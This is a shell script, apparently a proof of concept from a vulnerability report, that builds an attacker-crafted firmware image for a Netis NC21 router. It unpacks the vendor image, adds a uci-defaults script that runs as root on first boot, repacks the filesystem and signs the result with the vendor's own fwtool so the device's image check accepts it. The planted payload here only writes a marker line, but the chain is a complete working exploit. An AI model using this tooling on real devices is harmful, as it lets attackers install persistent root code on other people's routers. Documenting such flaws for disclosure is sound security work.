#!/bin/sh
# Build an attacker-crafted Netis NC21 firmware image that passes the device's own image check.
# Commands as executed on the server (read-only on the vendor image; work files in a scratch dir).
#   usage: sh build_crafted_firmware.sh <vendor.bin> <scratch_dir>
# Needs: unsquashfs/mksquashfs/qemu-mipsel (conda env iotverify has squashfs-tools; qemu-user is in /usr/bin).
set -e
FW="$1"; W="$2"
SQ_OFF=2726171          # 0x29991B, squashfs start (see poc/verify_layout.py)
SQ_LEN=7965178          # bytes_used from the squashfs superblock
META_OFF=10747904       # 0xA40000, fwtool metadata block of the vendor image
mkdir -p "$W"; cd "$W"

# 1) unpack
dd if="$FW" of=rootfs.squashfs bs=1 skip=$SQ_OFF count=$SQ_LEN status=none
unsquashfs -no-xattrs -d rootfs rootfs.squashfs >/dev/null 2>&1 || true

# 2) attacker content: a uci-defaults script runs as root on the first boot of the new firmware
cat > rootfs/etc/uci-defaults/99-cve-poc-marker <<'EOF'
#!/bin/sh
echo "CVE-POC attacker code ran as uid=$(id -u) on $(uname -n) at $(date)" >> /etc/cve_poc_marker
exit 0
EOF
chmod 755 rootfs/etc/uci-defaults/99-cve-poc-marker
# (the run recorded in the report used poc/craft_firmware.py, which writes a 4-line comment header first)

# 3) repack and assemble: vendor uImage header + kernel, new squashfs, 0xFF padding up to 0xA40000
mksquashfs rootfs crafted.squashfs -comp xz -b 262144 -no-xattrs -all-root -noappend -no-recovery -no-exports -no-progress
dd if="$FW" of=crafted.bin bs=1 count=$SQ_OFF status=none
cat crafted.squashfs >> crafted.bin
python3 -I -c "import sys;p='crafted.bin';d=open(p,'rb').read();open(p,'wb').write(d+b'\xff'*(0xA40000-len(d)))"

# 4) stamp it with the vendor's own fwtool (extracted from the firmware, no key involved)
qemu-mipsel -L rootfs rootfs/usr/bin/fwtool -q -i meta.json "$FW"
qemu-mipsel -L rootfs rootfs/usr/bin/fwtool -I meta.json crafted.bin
qemu-mipsel -L rootfs rootfs/usr/bin/fwtool -q -i meta.check crafted.bin && cat meta.check
ls -l crafted.bin; md5sum crafted.bin
